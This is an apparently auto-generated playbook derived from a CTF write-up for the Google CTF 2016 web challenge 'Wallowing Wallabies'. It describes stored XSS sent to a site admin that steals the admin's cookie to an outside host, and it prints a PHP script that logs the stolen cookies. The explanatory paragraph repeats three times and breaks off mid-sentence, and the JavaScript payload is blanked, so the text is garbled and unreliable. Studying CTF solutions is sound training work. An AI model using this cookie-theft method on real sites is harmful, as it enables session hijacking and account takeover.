# Wallowing Wallabies (Web, 25pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-11EEB52B9B38C7D4`
> Repository: bl4de/ctf
> Original path: 2016/Google_CTF_2016/Wallowing_Wallabies_Web_25/README.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/Google_CTF_2016/Wallowing_Wallabies_Web_25/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2016
**Difficulty:** 

## Description

Wallowing Wallabies provides enterprise contract management - we'd like to find out how easy it is to perform corporate espionage against them.

## Concept

Wallowing Wallabies provides enterprise contract management - we'd like to find out how easy it is to perform corporate espionage against them.

## Objective

Reproduce the documented solution for Wallowing Wallabies (Web, 25pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

file

## Phases

### exploitation: Solution

We've got web page with no visible navigation or form except Home page: Quick look at _robots.txt_ reveals some hidden content: Web page at _/deep-blue-sea/team/vendors_ contains form with two fields: Text field was vulnerable to XSS and allows to put payload with simple JavaScript to steal cookie: This payload was saved in message sent to site admin. At _http://sword.x10host.com/_ simple PHP script saves stolen cookie: After a couple of minutes someone "read" message and _cookies.txt_ file on _

Documented artifact:
User-agent: *
Disallow: /deep-blue-sea/
Disallow: /deep-blue-sea/team/
# Yes, these are alphabet puns :)
Disallow: /deep-blue-sea/team/characters
Disallow: /deep-blue-sea/team/paragraphs
Disallow: /deep-blue-sea/team/lines
Disallow: /deep-blue-sea/team/runes
Disallow: /deep-blue-sea/team/vendors

### exploitation: Solution (command 2)

We've got web page with no visible navigation or form except Home page: Quick look at _robots.txt_ reveals some hidden content: Web page at _/deep-blue-sea/team/vendors_ contains form with two fields: Text field was vulnerable to XSS and allows to put payload with simple JavaScript to steal cookie: This payload was saved in message sent to site admin. At _http://sword.x10host.com/_ simple PHP script saves stolen cookie: After a couple of minutes someone "read" message and _cookies.txt_ file on _

Documented artifact:

document.write('');

### exploitation: Solution (command 3)

We've got web page with no visible navigation or form except Home page: Quick look at _robots.txt_ reveals some hidden content: Web page at _/deep-blue-sea/team/vendors_ contains form with two fields: Text field was vulnerable to XSS and allows to put payload with simple JavaScript to steal cookie: This payload was saved in message sent to site admin. At _http://sword.x10host.com/_ simple PHP script saves stolen cookie: After a couple of minutes someone "read" message and _cookies.txt_ file on _

```php
<?php

if (isset($_GET["c"])) {
	$cookie = $_GET["c"];
	file_put_contents("cookies.txt", $cookie);
}
```

## Source

- Repository: `bl4de/ctf`
- Path: `2016/Google_CTF_2016/Wallowing_Wallabies_Web_25/README.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/Google_CTF_2016/Wallowing_Wallabies_Web_25/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
